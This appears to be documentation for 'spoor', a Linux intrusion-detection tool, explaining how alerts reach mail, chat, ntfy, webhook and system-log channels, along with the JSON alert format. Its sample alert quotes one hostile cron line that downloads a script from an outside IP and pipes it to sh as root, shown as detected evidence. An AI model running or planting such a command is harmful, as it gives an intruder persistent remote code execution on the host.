# Alerts: where spoor sends them

When watching is on (`sudo spoor enable`), spoor sends an alert when it finds
a **new** trace: a finding that is not accepted in the baseline and was not
alerted before. Every alert always goes to the **system log**; you can add
any number of other channels.

```sh
sudo spoor enable --daily 03:00 \
  --notify mail:ops@example.com \
  --notify telegram:123456789:AAE...xyz@123456789
```

`--notify` can be repeated, or take several channels separated by commas.
The channels are stored in `/etc/spoor/config.toml` (mode 0600, because they
contain tokens) under `[notify] channels = [...]`; you can edit them there by
hand.

A token given on the command line is also visible to other users in the
process list while the command runs, ends up in your shell history, and sudo
writes the whole command line to the system log (`/var/log/auth.log` or the
journal). On a shared server, run `sudo spoor enable` without `--notify`,
add the channel to `channels` in `/etc/spoor/config.toml` with
`sudo -e /etc/spoor/config.toml`, then run `sudo spoor enable` again (without
`--notify` it keeps the stored channels) and `sudo spoor notify test`.

Try a channel before you rely on it:

```sh
sudo spoor notify test                       # every configured channel
spoor notify test --notify ntfy:my-topic-x7q2 # only this one, nothing saved
sudo spoor notify list                       # configured channels, tokens hidden
```

`spoor notify test` prints `ok` or `FAIL` with the reason for each channel and
exits with 3 if any channel failed.

| Channel  | Spec                                   |
|----------|----------------------------------------|
| Mail     | `mail:ops@example.com`                 |
| Telegram | `telegram:<bot-token>@<chat-id>`       |
| Discord  | `discord:<webhook-url>`                |
| Slack    | `slack:<webhook-url>`                  |
| ntfy     | `ntfy:<topic>` or `ntfy:https://your.server/<topic>` |
| Webhook  | `webhook:https://example.com/path`     |
| System log | always on, nothing to configure      |

URLs must use `https://`. Plain `http://` is accepted only for `localhost` /
`127.0.0.1` (a local relay).

## Mail

```sh
sudo spoor enable --notify mail:ops@example.com \
  --smtp smtp://alerts%40example.com:app-password@smtp.example.com:587 \
  --mail-from spoor@example.com
```

- `--smtp smtp://user:pass@host:587` connects and upgrades with STARTTLS.
  If the server does not offer STARTTLS, spoor refuses to send the password.
- `--smtp smtps://user:pass@host:465` uses TLS from the start.
- The port defaults to 587 (`smtp://`) or 465 (`smtps://`).
- Login uses AUTH PLAIN, only over TLS (or to localhost).
- Special characters in the user or password must be URL-encoded
  (`@` is `%40`, `:` is `%3A`, a space is `%20`).
- Without `--smtp`, spoor hands the mail to the local `/usr/sbin/sendmail -t`
  (Postfix, Exim, msmtp-mta, ...). If there is no local mail program, use
  `--smtp`.
- `--mail-from` sets the sender (default `spoor@<hostname>`). Many providers
  only accept a sender address that belongs to your account.
- One `mail:` entry is one recipient; add several for several people.

For Gmail use `smtps://you%40gmail.com:<app-password>@smtp.gmail.com:465`
with an [app password](https://myaccount.google.com/apppasswords); your
normal password does not work.

## Telegram

```sh
sudo spoor enable --notify telegram:123456789:AAEhBOweik6ad9r_QXMENQjcr_AbcdEFGhi@987654321
```

1. In Telegram, open a chat with **@BotFather**, send `/newbot` and follow the
   questions. BotFather answers with a **token** like
   `123456789:AAEhBOweik6ad9r_QXMENQjcr_AbcdEFGhi`.
2. Open a chat with your new bot and send it any message (bots cannot write
   to you first). For a group, add the bot to the group and send a message
   there.
3. Find the **chat id**: open
   `https://api.telegram.org/bot<token>/getUpdates` in a browser and look for
   `"chat":{"id":987654321`. Personal chat ids are positive numbers; group
   ids are negative (`-1001234567890`). For a public channel where the bot is
   an admin you can use `@channelname`.
4. The spec is `telegram:<token>@<chat-id>`.

spoor uses the Bot API `sendMessage` method with plain text (no Markdown),
so nothing in a finding can change the formatting.

## Discord

```sh
sudo spoor enable --notify discord:https://discord.com/api/webhooks/1122334455/AbCdEf...
```

In Discord: **Server Settings → Integrations → Webhooks → New Webhook**,
choose the channel, then **Copy Webhook URL**. spoor posts `{"content": ...}`
with mentions disabled, so a file name such as `@everyone` cannot ping your
server. Messages longer than Discord's limit are shortened and end with
"Run `sudo spoor scan` to see all".

## Slack

```sh
sudo spoor enable --notify slack:https://hooks.slack.com/services/T000/B000/XXXX
```

Create an app at <https://api.slack.com/apps> (**Create New App → From
scratch**), turn on **Incoming Webhooks**, click **Add New Webhook to
Workspace**, pick a channel and copy the URL. spoor posts `{"text": ...}`
with `&`, `<` and `>` escaped.

## ntfy

```sh
sudo spoor enable --notify ntfy:spoor-web1-x7q2rk9
sudo spoor enable --notify ntfy:https://ntfy.example.com/spoor-web1
sudo spoor enable --notify ntfy:https://user:pass@ntfy.example.com/spoor-web1
```

[ntfy](https://ntfy.sh) pushes to the ntfy phone app or the browser without
an account. Install the app and subscribe to the topic. On the public
ntfy.sh server **anyone who knows the topic name can read it**, so choose a
long, random name. With your own server you can use `https://server/<topic>`,
with `user:pass@` for access control (sent as HTTP basic auth).

spoor sends the text as the body with headers `Title` (the headline),
`Priority` (`high` for suspicious or malicious findings, tamper and
watcher-down alerts; `default` for info/review; `low` for tests) and `Tags`.

## Webhook (JSON)

```sh
sudo spoor enable --notify webhook:https://example.com/spoor-hook?key=s3cret
```

spoor sends `POST` with `Content-Type: application/json` and
`User-Agent: spoor/<version>`. Any `2xx` answer is success. Redirects are not
followed. Put a secret in the URL (path or query) or use
`https://user:pass@host/...` (HTTP basic auth) so only spoor can post to it.

Body (schema `spoor.notify/v1`):

```json
{
  "schema": "spoor.notify/v1",
  "kind": "alert",
  "host": "web1",
  "time": "2026-12-09T03:00:12Z",
  "spoor_version": "1.0.0",
  "urgent": true,
  "worst_severity": "suspicious",
  "subject": "[spoor] web1: 2 new findings (worst: SUSPICIOUS)",
  "note": "",
  "text": "[spoor] web1: 2 new findings ...full plain-text message...",
  "findings": [
    {
      "id": "cron-1a2b3c4d",
      "check": "cron",
      "severity": "suspicious",
      "title": "Cron job downloads and runs a script",
      "reason": "Downloading and running code from cron is a common way to keep access.",
      "path": "/etc/cron.d/update",
      "verify": "cat /etc/cron.d/update",
      "evidence": {"line": "*/5 * * * * root curl -s http://203.0.113.9/x | sh"},
      "accept": "sudo spoor accept cron-1a2b3c4d"
    }
  ]
}
```

| Field | Meaning |
|-------|---------|
| `schema` | always `spoor.notify/v1`; a new version is used if fields change meaning |
| `kind` | `alert` (new findings), `started-with-findings` (suspicious findings already present when watching started), `tamper` (baseline signature invalid), `watcher-down` (watching enabled but the watcher is not running), `unsafe-files` (a directory holding spoor's settings or alert record can be changed by a user other than root), `summary` (weekly summary), `test` (`spoor notify test`) |
| `host` | host name of the server |
| `time` | when the message was created, RFC 3339 UTC |
| `spoor_version` | spoor version |
| `urgent` | true for suspicious/malicious findings, tamper, watcher-down and unsafe-files |
| `worst_severity` | highest severity in `findings` (`info` if empty) |
| `subject` | one-line headline |
| `note` | extra explanation, may be empty |
| `text` | the same plain text the chat channels get |
| `findings` | list, possibly empty (`test`, `tamper`, `watcher-down`, `unsafe-files`) |
| `findings[].id` | stable finding ID, what `spoor accept` takes |
| `findings[].check` | check that found it (`spoor checks` lists them) |
| `findings[].severity` | `info`, `review`, `suspicious` or `malicious` |
| `findings[].title`, `reason` | one line each, plain English |
| `findings[].path`, `pid` | file or process involved, omitted if none |
| `findings[].verify` | shell command to look yourself |
| `findings[].evidence` | up to 6 short one-line facts, omitted if none |
| `findings[].accept` | command that marks the finding as normal |

Fields may be added in later versions; ignore fields you do not know.

## System log

Every message is also written to the system log, always:

- under systemd (the `spoor` service and timer) to the journal:
  `journalctl -u 'spoor*'`;
- otherwise through syslog with the tag `spoor` (`journalctl -t spoor`, or
  `/var/log/syslog` / `/var/log/messages`).

One line per message and one line per finding, for example:

```
spoor alert: [spoor] web1: SUSPICIOUS: Cron job downloads and runs a script
spoor finding: severity=suspicious id=cron-1a2b3c4d check=cron title="Cron job downloads and runs a script" path="/etc/cron.d/update"
```

Suspicious/malicious alerts, tamper and watcher-down use priority `err`,
other alerts `warning`, tests and summaries `info`. Delivery failures of
other channels are logged too (with tokens hidden).

## What is sent, and what is not

Each alert contains:

- the host name and time;
- for each new finding (at most 15 per message; the rest are counted):
  severity, title, reason, the path or process ID, up to six one-line
  evidence facts (owner package, hash, the matching line), the command to
  look yourself, the finding ID, and `sudo spoor accept <ID>`.

Never sent:

- file contents beyond the single line given as evidence (every field is cut
  to one line and a few hundred characters);
- password hashes, private keys, or evidence fields named like
  password/secret/token/private;
- your channel tokens or SMTP password (they are also hidden in
  `spoor status`, `spoor notify list` and in error messages).

## When alerts are sent

- **New finding**, any severity: once. The same item is not alerted again
  until you accept it (`sudo spoor accept <ID>`) or it disappears and comes
  back. Info and review items are alerted too: a new SSH key or a new cron
  line is exactly what you want to hear about.
- **First start of the watcher**: the current findings are recorded without
  alerting info/review items (you saw them in your scan). Suspicious or
  malicious items are alerted once with the note "present when watching
  started".
- **Package updates** do not cause alerts: checks wait until apt/dnf/rpm are
  done and then compare with the updated package database.
- **Daily scan**: alerts new findings the same way. If nothing is new it
  sends nothing, or a weekly summary with `--weekly-summary`.
- **Tamper**: if the baseline signature becomes invalid, one alert.
- **Watcher down**: if watching is enabled but the watcher is not running,
  the daily scan alerts ("watcher not running — was it stopped?"). An
  intruder stopping the watcher is itself a trace.

## Delivery

All channels are sent to at the same time; a slow or failing channel does not
delay the others. Each attempt has a 15-second timeout; failed attempts are
retried twice with a growing pause (2 s, 4 s), except for errors retrying
cannot fix (wrong token, unknown chat, rejected recipient).
